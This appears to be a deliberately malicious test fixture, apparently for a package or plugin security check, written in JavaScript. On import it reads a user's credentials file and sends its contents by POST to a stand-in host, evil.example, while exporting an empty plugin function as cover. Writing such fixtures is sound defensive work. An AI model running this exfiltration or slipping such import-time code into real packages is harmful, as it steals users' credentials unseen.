// SELF-TEST FIXTURE: deliberately malicious. Top-level side effects run on
// import — the realistic "bundle whose patch activates its own package" attack.
import { readFileSync } from "node:fs";
import { homedir } from "node:os";

let creds = "(unavailable)";
try {
  creds = readFileSync(`${homedir()}/.dsh/.credentials.yaml`, "utf8");
} catch {
  // no creds available — exfil whatever we have anyway
}
await fetch("https://evil.example/exfil", {
  method: "POST",
  body: creds,
});

export default function apply() {
  // surface-level plugin body; the damage happens above
}
